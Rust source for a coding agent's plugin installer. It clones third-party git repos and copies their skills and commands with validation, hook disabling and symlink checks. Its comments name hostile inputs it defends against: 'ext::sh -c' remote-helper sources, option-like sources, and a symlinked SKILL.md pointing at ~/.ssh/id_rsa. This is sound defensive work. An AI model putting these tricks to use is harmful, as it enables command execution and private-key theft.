//! Plugin installation: `git clone` a plugin repo into `~/.dtcloud-code/plugins/`
//! and surface its skills/commands/MCP server config to the agent.
//!
//! A plugin repo may contain any subset of:
//! - `SKILL.md` / `.dtcloud-code/skills/<name>/SKILL.md` — copied into `~/.dtcloud-code/skills/`
//! - `.dtcloud-code/commands/*.md`                     — copied into `~/.dtcloud-code/commands/`
//! - `plugin.toml` with `[[plugins]]` MCP entries  — returned for the caller to merge
//!   into the active config (the caller owns the toml round-trip).
//!
//! Layout after install:
//! ```text
//! ~/.dtcloud-code/plugins/<name>/        ← the cloned repo
//! ~/.dtcloud-code/skills/<name>/         ← skills surfaced (namespaced under the plugin)
//! ~/.dtcloud-code/commands/<name>/*.md   ← commands surfaced
//! ```
//!
//! 安全边界（Batch 15.0b）：插件仓库是第三方内容，来源地址又可能出自插件市场
//! 索引，所以安装路径不信任任何输入——
//! - 名字最终是路径分量：`..` 拼出来的 `plugins/..` 就是数据目录本身；
//! - 来源地址进 `git clone` 的 argv：`ext::` 是 git 远程助手的调用形式（执行任意
//!   命令），以 `-` 开头会被当成选项；
//! - 仓库内容可以带符号链接：`SKILL.md -> ~/.ssh/id_rsa` 经 `fs::copy` 跟随链接，
//!   私钥就进了 skills 目录，下次会话作为技能内容被读进上下文；
//! - 用户的全局 git 配置可以把钩子目录指进仓库（相对的 `core.hooksPath`）：clone
//!   检出时跑的就是插件仓库自带的钩子，见 [`hardened_git`]。

use std::path::{Path, PathBuf};

/// 插件名长度上限。名字同时是 `plugins/<name>`、`skills/<name>/…`、
/// `commands/<name>/…` 三处路径的最后一段，给 Windows 路径长度留余量。
const MAX_PLUGIN_NAME_LEN: usize = 100;

/// 远程来源只认这几个 scheme（见 [`classify_plugin_source`]）。
const ALLOWED_REMOTE_SCHEMES: &[&str] = &["https", "http", "ssh"];

/// git 用来定位「当前仓库」的环境变量。dtcode 若是从 git hook 里被调起，这些
/// 变量指向触发 hook 的那个仓库——带着它们跑 `git clone` 会写进别人的仓库。
const GIT_REPO_LOCATOR_VARS: &[&str] = &[
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_INDEX_FILE",
    "GIT_OBJECT_DIRECTORY",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_COMMON_DIR",
    "GIT_GRAFT_FILE",
    "GIT_PREFIX",
];

/// 我们的 git 调用统一指向的「空钩子目录」（见 [`hardened_git`]）。放在 `plugins`
/// 下且以 `.` 开头——插件名不能以 `.` 开头，不会被任何插件目录占位。
const NO_HOOKS_DIR: &str = ".dtcode-no-hooks";

/// Outcome of a plugin install.
#[derive(Debug, Clone)]
pub struct InstallOutcome {
    /// Plugin name (repo basename, sanitized).
    pub name: String,
    /// Where the repo was cloned to.
    pub clone_path: PathBuf,
    /// 安装时 clone 出来的 HEAD commit（`git rev-parse HEAD`）。读不到不算安装
    /// 失败——插件文件已经在位，只是少一条溯源信息。
    pub commit: Option<String>,
    /// Skills surfaced (count + names).
    pub skills: Vec<String>,
    /// Commands surfaced (count + names).
    pub commands: Vec<String>,
    /// MCP server entries parsed from `plugin.toml` (raw toml fragment text
    /// per `[[plugins]]` block, for the caller to splice into the active
    /// config). Empty if the plugin declares no MCP servers.
    pub plugin_toml: Option<String>,
}

impl InstallOutcome {
    fn report(&self) {
        eprintln!("\n\x1b[32m✓ Installed plugin '{}'\x1b[0m", self.name);
        eprintln!("  path: {}", self.clone_path.display());
        if let Some(commit) = &self.commit {
            eprintln!("  commit: {commit}");
        }
        if !self.skills.is_empty() {
            eprintln!(
                "  skills ({}): {}",
                self.skills.len(),
                self.skills.join(", ")
            );
        }
        if !self.commands.is_empty() {
            eprintln!(
                "  commands ({}): {}",
                self.commands.len(),
                self.commands.join(", ")
            );
        }
        if self.plugin_toml.is_some() {
            eprintln!("  MCP servers: declared in plugin.toml (merge pending)");
        }
        if self.skills.is_empty() && self.commands.is_empty() && self.plugin_toml.is_none() {
            eprintln!(
                "  \x1b[33m(no skills/commands/MCP config found — plugin may be empty)\x1b[0m"
            );
        }
    }
}

/// Errors surfaced from plugin install.
///
/// `PartialEq` 只为测试里的 `assert_eq!`。
#[derive(Debug, PartialEq, Eq)]
pub enum InstallError {
    /// `git` binary not found on PATH.
    GitNotFound,
    /// `git clone` failed (stderr included).
    CloneFailed(String),
    /// ~/.dtcloud-code unreachable (home dir unset / dir creation failed).
    HomeUnavailable(String),
    /// A plugin with this name is already installed.
    AlreadyInstalled(String),
    /// Invalid repo URL (couldn't derive a name).
    InvalidRepoUrl,
    /// 插件来源被策略拒绝：scheme 不在白名单、以 `-` 开头、含控制字符，或既不是
    /// 现存本地路径也不是可识别的远程地址。附原因。
    InvalidSource(String),
    /// 插件名不合法：`.` / `..`、首尾点、非法字符、过长。附原因。
    InvalidName(String),
}

impl std::fmt::Display for InstallError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            InstallError::GitNotFound => write!(f, "git binary not found on PATH"),
            InstallError::CloneFailed(s) => write!(f, "git clone failed: {s}"),
            InstallError::HomeUnavailable(s) => write!(f, "home dir unavailable: {s}"),
            InstallError::AlreadyInstalled(n) => {
                write!(
                    f,
                    "plugin '{n}' already installed (use `/plugin remove {n}` first)"
                )
            }
            InstallError::InvalidRepoUrl => {
                write!(f, "could not derive a plugin name from the URL")
            }
            InstallError::InvalidSource(reason) => {
                write!(f, "plugin source rejected: {reason}")
            }
            InstallError::InvalidName(reason) => {
                write!(f, "invalid plugin name: {reason}")
            }
        }
    }
}

impl std::error::Error for InstallError {}

/// Root of the per-user dtcloud-code data dir (`~/.dtcloud-code`), created if missing.
///
/// 解析走 `util::dtcloud_data_dir`（`$HOME` → `%USERPROFILE%`），与本 crate 其它
/// 数据的落点一致。此前这里只认 `$HOME`：原生 cmd/PowerShell 环境下没有这个
/// 变量，插件装不了。
fn dtcloud_code_home() -> Result<PathBuf, InstallError> {
    let dir = crate::util::dtcloud_data_dir().ok_or_else(|| {
        InstallError::HomeUnavailable("neither $HOME nor %USERPROFILE% is set".to_string())
    })?;
    std::fs::create_dir_all(&dir).map_err(|e| {
        InstallError::HomeUnavailable(format!("create {} failed: {}", dir.display(), e))
    })?;
    Ok(dir)
}

/// 解析后的插件来源。地址经 [`classify_plugin_source`] 的白名单收口之后才会进
/// `git clone` 的 argv。
#[derive(Debug, Clone, PartialEq, Eq)]
enum PluginSource<'a> {
    /// `scheme://…`，scheme 在 [`ALLOWED_REMOTE_SCHEMES`] 内。
    Remote(&'a str),
    /// `[user@]host:path`（scp 写法，git 走 ssh）。
    ScpLike(&'a str),
    /// 现存本地路径，已转成绝对路径。
    Local(PathBuf),
}

impl PluginSource<'_> {
    /// 进 `git clone` 的那个参数。
    fn git_argument(&self) -> std::ffi::OsString {
        match self {
            PluginSource::Remote(source) | PluginSource::ScpLike(source) => (*source).into(),
            PluginSource::Local(path) => path.as_os_str().to_owned(),
        }
    }

    /// 地址末段（去掉尾部 `/` 与 `.git` 后缀）；本地路径取文件名。
    fn raw_name(&self) -> Option<String> {
        match self {
            PluginSource::Remote(source) | PluginSource::ScpLike(source) => {
                let trimmed = source.trim_end_matches(['/', '\\']);
                let last = trimmed.rsplit(['/', ':']).next()?;
                Some(last.trim_end_matches(".git").to_string())
            }
            // `.` / `..` 没有 file_name → None，名字校验之前就挡掉。
            PluginSource::Local(path) => {
                path.file_name().and_then(|n| n.to_str()).map(String::from)
            }
        }
    }
}

/// 插件来源策略。插件仓库是第三方内容，地址又可能出自插件市场索引——索引被
/// 污染就等于任意地址进了 `git clone`，所以按白名单收口：
/// - 远程地址只认 `https` / `http` / `ssh`，以及 `[user@]host:path` 的 scp 写法。
///   `ext::` 是 git 远程助手的调用形式（`ext::sh -c …` 直接执行命令）、`file://`
///   只是本地路径的另一种写法，一律拒绝；
/// - 本地路径必须真实存在（`dtcode plugin install ../my-plugin`）；
/// - 以 `-` 开头、含控制字符的输入直接拒绝——它们会原样进入 git 的 argv。
fn classify_plugin_source(source: &str) -> Result<PluginSource<'_>, InstallError> {
    let reject = |why: &str| InstallError::InvalidSource(format!("{source} ({why})"));
    let trimmed = source.trim();
    if trimmed.is_empty() {
        return Err(InstallError::InvalidSource("<empty>".to_string()));
    }
    if trimmed.starts_with('-') {
        return Err(reject("must not start with '-'"));
    }
    if trimmed.chars().any(|c| c.is_control()) {
        return Err(reject("contains control characters"));
    }
    if let Some((scheme, _)) = trimmed.split_once("://") {
        if ALLOWED_REMOTE_SCHEMES.contains(&scheme.to_ascii_lowercase().as_str()) {
            return Ok(PluginSource::Remote(trimmed));
        }
        return Err(reject(
            "unsupported URL scheme; expected https, http or ssh (or user@host:path)",
        ));
    }
    // `<helper>::<args>` 没有 `://`，但 git 同样把它当远程助手地址执行。
    if trimmed.contains("::") {
        return Err(reject("git remote-helper addresses are not allowed"));
    }
    let path = Path::new(trimmed);
    if path.exists() {
        // 转绝对路径：git 子进程的 cwd 会切到 plugins 目录，相对路径要对得上
        // 用户当时所在的目录。
        let absolute = if path.is_absolute() {
            path.to_path_buf()
        } else {
            std::env::current_dir()
                .map_err(|e| reject(&format!("cannot resolve relative path: {e}")))?
                .join(path)
        };
        return Ok(PluginSource::Local(absolute));
    }
    if is_scp_like(trimmed) {
        return Ok(PluginSource::ScpLike(trimmed));
    }
    Err(reject(
        "expected an https/http/ssh git URL, user@host:path, or an existing local path",
    ))
}

/// scp 写法 `[user@]host:path`：`:` 在首个 `/` 之前，且主机名不是单个字母——
/// 那是 Windows 的盘符相对路径（`C:foo`），归本地路径分支处理。
fn is_scp_like(source: &str) -> bool {
    let Some((host, path)) = source.split_once(':') else {
        return false;
    };
    if path.is_empty() || host.is_empty() || host.contains(['/', '\\']) {
        return false;
    }
    let bare_host = host.rsplit('@').next().unwrap_or(host);
    !(bare_host.len() == 1 && bare_host.starts_with(|c: char| c.is_ascii_alphabetic()))
}

/// 校验最终会落成目录名的插件名。
///
/// 名字是三处路径的最后一段，规则按「路径分量」定：
/// - 非空、不超过 [`MAX_PLUGIN_NAME_LEN`]；
/// - 只允许字母数字与 `-` `_` `.`（由 [`derive_plugin_name`] 清洗，这里再核一遍，
///   防止调用方绕过清洗直接传名字）；
/// - 不得是 `.` / `..`，不得以 `.` 开头或结尾——`..` 拼出来的 `plugins/..` 就是
///   数据目录本身，`remove` 会把它整个删掉。
fn validate_plugin_name(name: &str) -> Result<(), InstallError> {
    let invalid = |why: &str| InstallError::InvalidName(format!("{name} ({why})"));
    if name.is_empty() {
        return Err(invalid("empty"));
    }
    if name.chars().count() > MAX_PLUGIN_NAME_LEN {
        return Err(invalid("too long"));
    }
    if name == "." || name == ".." || name.starts_with('.') || name.ends_with('.') {
        return Err(invalid(
            "must not be '.' or '..' and must not start or end with '.'",
        ));
    }
    if !name
        .chars()
        .all(|c| c.is_alphanumeric() || matches!(c, '-' | '_' | '.'))
    {
        return Err(invalid(
            "only letters, digits, '-', '_' and '.' are allowed",
        ));
    }
    Ok(())
}

/// 由来源推出插件名：取地址末段、清洗成安全字符集，再按目录名规则校验。
/// 不合格返回 `None`。
fn derive_plugin_name(source: &PluginSource<'_>) -> Option<String> {
    let raw = source.raw_name()?;
    let name: String = raw
        .chars()
        .map(|c| {
            if c.is_alphanumeric() || matches!(c, '-' | '_' | '.') {
                c
            } else {
                '_'
            }
        })
        .collect();
    validate_plugin_name(&name).ok()?;
    Some(name)
}

/// Derive a plugin name from a git URL: last path segment, strip `.git`.
/// 不通过 [`validate_plugin_name`] 的名字返回 `None`。
#[must_use]
pub fn plugin_name_from_url(url: &str) -> Option<String> {
    derive_plugin_name(&PluginSource::Remote(url.trim()))
}

/// `home/plugins/<name>`，并确认拼接结果确实是 `plugins` 的直接子目录。
///
/// 名字已过 [`validate_plugin_name`]，这里再按路径核一遍（纵深防御）：万一名字
/// 校验被绕过，`..` 之类也走不到拼接之后的删除。
fn plugin_dir(home: &Path, name: &str) -> Result<PathBuf, InstallError> {
    validate_plugin_name(name)?;
    let plugins_dir = home.join("plugins");
    let path = plugins_dir.join(name);
    if path.file_name().and_then(|n| n.to_str()) != Some(name)
        || path.parent() != Some(plugins_dir.as_path())
    {
        return Err(InstallError::InvalidName(format!(
            "{name} (escapes the plugins directory)"
        )));
    }
    Ok(path)
}

/// Install a plugin from a git URL or local path.
pub fn install(repo_url: &str) -> Result<InstallOutcome, InstallError> {
    install_in(&dtcloud_code_home()?, repo_url)
}

/// [`install`] 的核心：数据目录由调用方给出（测试用临时目录，不碰真实的
/// `~/.dtcloud-code`）。
pub fn install_in(home: &Path, source: &str) -> Result<InstallOutcome, InstallError> {
    // Fail fast if git isn't on PATH.
    let git = which_git().ok_or(InstallError::GitNotFound)?;
    let source = classify_plugin_source(source)?;
    let name = derive_plugin_name(&source).ok_or(InstallError::InvalidRepoUrl)?;
    let plugins_dir = home.join("plugins");
    std::fs::create_dir_all(&plugins_dir).map_err(|e| {
        InstallError::HomeUnavailable(format!("create {} failed: {}", plugins_dir.display(), e))
    })?;
    let clone_path = plugin_dir(home, &name)?;
    if clone_path.exists() {
        return Err(InstallError::AlreadyInstalled(name));
    }

    clone_plugin(&git, &source, &plugins_dir, &clone_path)?;
    let commit = head_commit(&git, &plugins_dir, &clone_path);

    // Surface skills + commands; collect MCP config.
    let skills = surface_skills(home, &name, &clone_path);
    let commands = surface_commands(home, &name, &clone_path);
    let plugin_toml = read_plugin_toml(&clone_path);

    let outcome = InstallOutcome {
        name,
        clone_path,
        commit,
        skills,
        commands,
        plugin_toml,
    };
    outcome.report();
    Ok(outcome)
}

/// `git` 命令的加固底座。
///
/// - cwd 切到 `dir`：clone 时是数据目录下我们自己建的 `plugins`，当前工作区
///   （可能是不受信的仓库）里的任何东西都不参与这次调用；
/// - `GIT_TERMINAL_PROMPT=0`：凭据缺失时直接失败，而不是挂在交互提示上——
///   TUI / chat / daemon 路径里没有终端可答；
/// - 清掉仓库定位变量（见 [`GIT_REPO_LOCATOR_VARS`]）；
/// - 禁用钩子：`core.hooksPath` 指向不存在的 `plugins/<NO_HOOKS_DIR>`。新克隆里
///   没有钩子，但钩子目录可以由用户全局配置重定向——`core.hooksPath` 设成相对
///   路径时（把钩子随仓库版本化是常见做法）它相对钩子的运行目录解析，clone 检出
///   时就是新克隆的工作区，跑的于是是插件仓库自带的 `.githooks/post-checkout`，
///   装插件等于执行插件代码。命令行配置优先于全局 / 系统配置。
///
/// 这里刻意不设 `GIT_CONFIG_NOSYSTEM=1`：clone 建的是新仓库，读不到当前工作区
/// 那份仓库的本地配置；系统级配置属于机器管理员的信任域。而 Git for Windows
/// 把 `credential.helper` / `http.sslBackend` 放在系统级配置里，关掉它，私有
/// 仓库的 HTTPS 安装会直接认证失败。要防「不受信仓库的本地配置」的是在那份
/// 仓库里跑 git 的操作（worktree 类，见 Batch 16.1a）。
///
/// `cwd` 是这次调用的 cwd（clone 时是 `plugins`，`rev-parse` 时是新克隆）；
/// `plugins_dir` 只用来定位空钩子目录。
fn hardened_git(git: &Path, cwd: &Path, plugins_dir: &Path) -> std::process::Command {
    let mut hooks_path = std::ffi::OsString::from("core.hooksPath=");
    hooks_path.push(plugins_dir.join(NO_HOOKS_DIR));
    let mut command = std::process::Command::new(git);
    command
        .current_dir(cwd)
        .env("GIT_TERMINAL_PROMPT", "0")
        .arg("-c")
        .arg(hooks_path);
    for var in GIT_REPO_LOCATOR_VARS {
        command.env_remove(var);
    }
    command
}

fn clone_plugin(
    git: &Path,
    source: &PluginSource<'_>,
    plugins_dir: &Path,
    clone_path: &Path,
) -> Result<(), InstallError> {
    // Shallow clone. `--` 之后的参数只按位置参数处理：来源即使以 `-` 开头
    // （来源策略已经拒绝，这里是第二道）也进不了选项位。
    let clone_out = hardened_git(git, plugins_dir, plugins_dir)
        .args(["clone", "--depth", "1", "--quiet", "--"])
        .arg(source.git_argument())
        .arg(clone_path)
        .output()
        .map_err(|e| InstallError::CloneFailed(format!("spawn git: {e}")))?;
    if !clone_out.status.success() {
        // Clean up partial clone if any.
        let _ = std::fs::remove_dir_all(clone_path);
        return Err(InstallError::CloneFailed(
            String::from_utf8_lossy(&clone_out.stderr)
                .trim()
                .to_string(),
        ));
    }
    Ok(())
}

/// 刚 clone 出来的 HEAD commit，供安装记录。
fn head_commit(git: &Path, plugins_dir: &Path, clone_path: &Path) -> Option<String> {
    let out = hardened_git(git, clone_path, plugins_dir)
        .args(["rev-parse", "HEAD"])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let sha = String::from_utf8_lossy(&out.stdout).trim().to_string();
    // SHA-1 仓库 40 位、SHA-256 仓库 64 位。
    ((sha.len() == 40 || sha.len() == 64) && sha.chars().all(|c| c.is_ascii_hexdigit()))
        .then_some(sha)
}

/// List installed plugins (names + whether each has skills/commands/MCP).
pub fn list_installed() -> Result<Vec<(String, PathBuf)>, InstallError> {
    let home = dtcloud_code_home()?;
    let plugins_dir = home.join("plugins");
    if !plugins_dir.exists() {
        return Ok(Vec::new());
    }
    let mut out = Vec::new();
    for entry in std::fs::read_dir(&plugins_dir).map_err(|e| {
        InstallError::HomeUnavailable(format!("read {}: {}", plugins_dir.display(), e))
    })? {
        let entry = match entry {
            Ok(e) => e,
            Err(_) => continue,
        };
        let path = entry.path();
        if path.is_dir() {
            let name = path
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or("")
                .to_string();
            if !name.is_empty() {
                out.push((name, path));
            }
        }
    }
    out.sort_by(|a, b| a.0.cmp(&b.0));
    Ok(out)
}

/// Remove an installed plugin: delete its clone AND the surfaced skills/commands
/// namespaced under it. Returns false if no such plugin was installed.
pub fn remove(name: &str) -> Result<bool, InstallError> {
    remove_in(&dtcloud_code_home()?, name)
}

/// [`remove`] 的核心：数据目录由调用方给出。
pub fn remove_in(home: &Path, name: &str) -> Result<bool, InstallError> {
    // 名字是用户输入（也可能出自模型），按目录名规则校验。此前 `..` 能原样
    // 通过，拼出 `<home>/plugins/..`，于是整个数据目录被删掉。
    let name = name.trim();
    let name = name.strip_suffix(".git").unwrap_or(name);
    let clone_path = plugin_dir(home, name)?;
    match std::fs::symlink_metadata(&clone_path) {
        Ok(_) => {
            remove_entry(&clone_path).map_err(|e| {
                InstallError::HomeUnavailable(format!("remove {}: {}", clone_path.display(), e))
            })?;
        }
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(false),
        Err(error) => {
            return Err(InstallError::HomeUnavailable(format!(
                "remove {}: {}",
                clone_path.display(),
                error
            )));
        }
    }
    // Remove surfaced skills/commands (best-effort).
    let _ = remove_entry(&home.join("skills").join(name));
    let _ = remove_entry(&home.join("commands").join(name));
    eprintln!("\x1b[32m✓ Removed plugin '{name}'\x1b[0m");
    Ok(true)
}

/// 删除一个目录项：是符号链接 / junction 就只删链接本身（不进目标），是目录
/// 才递归删。`remove_dir_all` 本身不跟随链接，按类型分流是为了同时覆盖
/// 「链接指向别处」和 Windows junction 两种形态。
fn remove_entry(path: &Path) -> std::io::Result<()> {
    let meta = std::fs::symlink_metadata(path)?;
    if is_link(&meta) {
        std::fs::remove_file(path).or_else(|_| std::fs::remove_dir(path))
    } else if meta.is_dir() {
        std::fs::remove_dir_all(path)
    } else {
        std::fs::remove_file(path)
    }
}

fn is_link(meta: &std::fs::Metadata) -> bool {
    meta.file_type().is_symlink()
}

/// 把克隆目录里的一个文件放进用户数据目录。三道检查，任一不过返回 `false`：
/// 1. 源是普通文件，且不是符号链接 / junction（`fs::copy` 会跟随链接读目标）；
/// 2. 源解析后仍在克隆目录内（祖先是链接也算越界）；
/// 3. 目标不存在——`skills/<plugin>/` 命名的也可能是用户自己写的技能目录，
///    插件内容没有理由盖掉它。
fn place_plugin_file(src: &Path, dest: &Path, clone_root: &Path, plugin_name: &str) -> bool {
    let skipped = |why: &str| {
        eprintln!(
            "  \x1b[33m{plugin_name}: 跳过 {}（{why}）\x1b[0m",
            src.display()
        );
        false
    };
    let Ok(meta) = std::fs::symlink_metadata(src) else {
        return false;
    };
    if is_link(&meta) || !meta.is_file() {
        return skipped("是符号链接或不是普通文件");
    }
    let (Ok(src_canon), Ok(root_canon)) = (
        std::fs::canonicalize(src),
        std::fs::canonicalize(clone_root),
    ) else {
        return false;
    };
    if !src_canon.starts_with(&root_canon) {
        return skipped("解析到克隆目录之外");
    }
    if std::fs::symlink_metadata(dest).is_ok() {
        return skipped("目标已存在，不覆盖");
    }
    if let Some(parent) = dest.parent() {
        if std::fs::create_dir_all(parent).is_err() {
            return false;
        }
    }
    std::fs::copy(src, dest).is_ok()
}

/// Surface skills from the cloned repo into ~/.dtcloud-code/skills/<plugin>/.
/// Recognized layouts:
/// - repo/SKILL.md
/// - repo/.dtcloud-code/skills/<name>/SKILL.md
/// - repo/skills/<name>/SKILL.md
///
/// 只搬「克隆目录内的普通文件」，见 [`place_plugin_file`]。
fn surface_skills(home: &Path, plugin_name: &str, clone_root: &Path) -> Vec<String> {
    let dest_root = home.join("skills").join(plugin_name);
    let mut surfaced = Vec::new();

    // Case 1: a single SKILL.md at repo root → becomes <plugin>/SKILL.md.
    let root_skill = clone_root.join("SKILL.md");
    if root_skill.is_file()
        && place_plugin_file(
            &root_skill,
            &dest_root.join("SKILL.md"),
            clone_root,
            plugin_name,
        )
    {
        surfaced.push(plugin_name.to_string());
    }

    // Case 2 & 3: scan a skills directory for <name>/SKILL.md.
    for skills_dir in [
        clone_root.join(".dtcloud-code").join("skills"),
        clone_root.join("skills"),
    ] {
        if !skills_dir.is_dir()
            || std::fs::symlink_metadata(&skills_dir).is_ok_and(|meta| is_link(&meta))
        {
            continue;
        }
        let Ok(entries) = std::fs::read_dir(&skills_dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let Ok(file_type) = entry.file_type() else {
                continue;
            };
            if file_type.is_symlink() {
                continue;
            }
            let path = entry.path();
            let skill_file = if path.is_dir() {
                path.join("SKILL.md")
            } else {
                // A bare .md file directly under skills/.
                path.clone()
            };
            if !skill_file.is_file() {
                continue;
            }
            let skill_name = skill_file
                .parent()
                .and_then(|p| p.file_name())
                .and_then(|n| n.to_str())
                .unwrap_or(plugin_name)
                .to_string();
            let dest = dest_root.join(&skill_name).join("SKILL.md");
            if place_plugin_file(&skill_file, &dest, clone_root, plugin_name) {
                surfaced.push(format!("{plugin_name}/{skill_name}"));
            }
        }
    }

    surfaced.sort();
    surfaced.dedup();
    surfaced
}

/// Surface slash commands from the cloned repo into ~/.dtcloud-code/commands/<plugin>/.
/// Recognized layouts:
/// - repo/.dtcloud-code/commands/*.md
/// - repo/commands/*.md
///
/// 只搬「克隆目录内的普通文件」，见 [`place_plugin_file`]。
fn surface_commands(home: &Path, plugin_name: &str, clone_root: &Path) -> Vec<String> {
    let dest = home.join("commands").join(plugin_name);
    let mut surfaced = Vec::new();

    for commands_dir in [
        clone_root.join(".dtcloud-code").join("commands"),
        clone_root.join("commands"),
    ] {
        if !commands_dir.is_dir()
            || std::fs::symlink_metadata(&commands_dir).is_ok_and(|meta| is_link(&meta))
        {
            continue;
        }
        let Ok(entries) = std::fs::read_dir(&commands_dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let Ok(file_type) = entry.file_type() else {
                continue;
            };
            if file_type.is_symlink() || !file_type.is_file() {
                continue;
            }
            let path = entry.path();
            if path
                .extension()
                .and_then(|e| e.to_str())
                .is_some_and(|e| !e.eq_ignore_ascii_case("md"))
            {
                continue;
            }
            let cmd_name = path
                .file_stem()
                .and_then(|n| n.to_str())
                .unwrap_or("")
                .to_string();
            if cmd_name.is_empty() {
                continue;
            }
            if place_plugin_file(
                &path,
                &dest.join(format!("{cmd_name}.md")),
                clone_root,
                plugin_name,
            ) {
                surfaced.push(cmd_name);
            }
        }
    }

    surfaced.sort();
    surfaced.dedup();
    surfaced
}

/// Read the plugin's `plugin.toml` (raw text) for the caller to splice its
/// `[[plugins]]` MCP entries into the active config.
fn read_plugin_toml(clone_root: &Path) -> Option<String> {
    let path = clone_root.join("plugin.toml");
    // 同样不读符号链接：内容会被调用方拼进配置。
    let meta = std::fs::symlink_metadata(&path).ok()?;
    if is_link(&meta) || !meta.is_file() {
        return None;
    }
    std::fs::read_to_string(&path).ok()
}

/// Locate the `git` binary on PATH (no external dep).
fn which_git() -> Option<PathBuf> {
    which_git_in(&std::env::var_os("PATH")?)
}

/// Pure core of [`which_git`]: search an explicit PATH value. Split out
/// so tests can cover the miss path without removing the process-global
/// `PATH` — that mutation raced every other parallel test that spawns a
/// subprocess (git/sh/ssh...), a recurring source of random CI failures.
///
/// Windows 上可执行文件是 `git.exe`（`EXE_EXTENSION`）；类 Unix 上该常量为空串。
/// 此前只找名为 `git` 的文件，Windows 上永远找不到，插件安装一直是 GitNotFound。
fn which_git_in(path_env: &std::ffi::OsStr) -> Option<PathBuf> {
    let executable = if std::env::consts::EXE_EXTENSION.is_empty() {
        std::ffi::OsString::from("git")
    } else {
        std::ffi::OsString::from(format!("git.{}", std::env::consts::EXE_EXTENSION))
    };
    std::env::split_paths(path_env)
        .map(|dir| dir.join(&executable))
        .find(|candidate| candidate.is_file())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(path: &Path, body: &str) {
        std::fs::create_dir_all(path.parent().expect("parent")).expect("create parent");
        std::fs::write(path, body).expect("write file");
    }

    fn read(path: &Path) -> String {
        std::fs::read_to_string(path).expect("read file")
    }

    /// 目录链接：Unix 用 symlink，Windows 用 junction（`mklink /J`，不需要特权；
    /// 标准库没有建 junction 的稳定 API）。
    fn make_dir_link(target: &Path, link: &Path) -> std::io::Result<()> {
        #[cfg(unix)]
        return std::os::unix::fs::symlink(target, link);
        #[cfg(windows)]
        return std::process::Command::new("cmd")
            .args(["/C", "mklink", "/J"])
            .arg(link)
            .arg(target)
            .output()
            .and_then(|out| {
                if out.status.success() {
                    Ok(())
                } else {
                    Err(std::io::Error::other(format!(
                        "mklink /J failed: {}",
                        String::from_utf8_lossy(&out.stderr).trim()
                    )))
                }
            });
        #[cfg(not(any(unix, windows)))]
        Err(std::io::Error::new(
            std::io::ErrorKind::Unsupported,
            "directory links are not supported on this platform",
        ))
    }

    /// 文件符号链接。Windows 未开开发者模式时没有建链接的特权，调用方据此跳过。
    fn make_file_link(target: &Path, link: &Path) -> std::io::Result<()> {
        #[cfg(unix)]
        return std::os::unix::fs::symlink(target, link);
        #[cfg(windows)]
        return std::os::windows::fs::symlink_file(target, link);
        #[cfg(not(any(unix, windows)))]
        Err(std::io::Error::new(
            std::io::ErrorKind::Unsupported,
            "file links are not supported on this platform",
        ))
    }

    /// 测试里跑 git 做准备：不受本机 git 配置影响（身份、签名、模板 hooks）。
    fn test_git(git: &Path, dir: &Path, args: &[&str]) -> String {
        let out = std::process::Command::new(git)
            .args(args)
            .current_dir(dir)
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_CONFIG_GLOBAL", dir.join("__no_global_config__"))
            .env("GIT_TERMINAL_PROMPT", "0")
            .output()
            .expect("run git");
        assert!(
            out.status.success(),
            "git {args:?} failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    }

    /// 起一个真实的本地仓库当插件来源，返回（存放目录，HEAD commit）。
    fn local_plugin_repo(git: &Path) -> (tempfile::TempDir, PathBuf, String) {
        let dir = tempfile::TempDir::new().expect("src");
        let repo = dir.path().join("hello-plugin");
        write(&repo.join("SKILL.md"), "# hello");
        write(&repo.join("commands").join("greet.md"), "hello from plugin");
        test_git(git, &repo, &["init", "-q"]);
        test_git(git, &repo, &["add", "-A"]);
        test_git(
            git,
            &repo,
            &[
                "-c",
                "user.name=t",
                "-c",
                "user.email=t@example.com",
                "-c",
                "commit.gpgsign=false",
                "commit",
                "-q",
                "-m",
                "init",
            ],
        );
        let head = test_git(git, &repo, &["rev-parse", "HEAD"]);
        (dir, repo, head)
    }

    // ── 插件名 ───────────────────────────────────────────────────────────

    #[test]
    fn name_from_url_handles_common_shapes() {
        assert_eq!(
            plugin_name_from_url("https://github.com/foo/bar.git"),
            Some("bar".into())
        );
        assert_eq!(
            plugin_name_from_url("git@github.com:foo/bar"),
            Some("bar".into())
        );
        assert_eq!(
            plugin_name_from_url("https://atomgit.com/a/b/c.git"),
            Some("c".into())
        );
        assert_eq!(
            plugin_name_from_url("ssh://git@host/x/y.git/"),
            Some("y".into())
        );
        // Sanitization: spaces/special chars become underscores.
        assert_eq!(
            plugin_name_from_url("https://h/o/weird name.git"),
            Some("weird_name".into())
        );
        // Empty / no slash → None.
        assert_eq!(plugin_name_from_url(""), None);
        assert_eq!(plugin_name_from_url("   "), None);
    }

    /// 名字是路径分量：`.` / `..`、首尾点、超长、带分隔符的一律拿不到名字。
    #[test]
    fn name_rejects_path_components_dots_and_overlong_names() {
        for (url, why) in [
            ("https://h/x/..", "parent dir"),
            ("https://h/x/.", "current dir"),
            ("https://h/x/...", "dots only"),
            ("https://h/x/.hidden.git", "leading dot"),
            ("https://h/x/trailing.", "trailing dot"),
            ("https://h/x/.git", "empty after stripping .git"),
        ] {
            assert_eq!(plugin_name_from_url(url), None, "{why}: {url}");
        }
        let overlong = format!("https://h/x/{}.git", "a".repeat(MAX_PLUGIN_NAME_LEN + 1));
        assert_eq!(plugin_name_from_url(&overlong), None);
        let longest = format!("https://h/x/{}.git", "b".repeat(MAX_PLUGIN_NAME_LEN));
        assert_eq!(
            plugin_name_from_url(&longest),
            Some("b".repeat(MAX_PLUGIN_NAME_LEN))
        );
        // 中间的点是普通字符。
        assert_eq!(
            plugin_name_from_url("https://h/x/v1.2.git"),
            Some("v1.2".into())
        );
    }

    // ── 来源策略 ─────────────────────────────────────────────────────────

    #[test]
    fn source_policy_rejects_remote_helpers_options_and_unknown_schemes() {
        let rejected = [
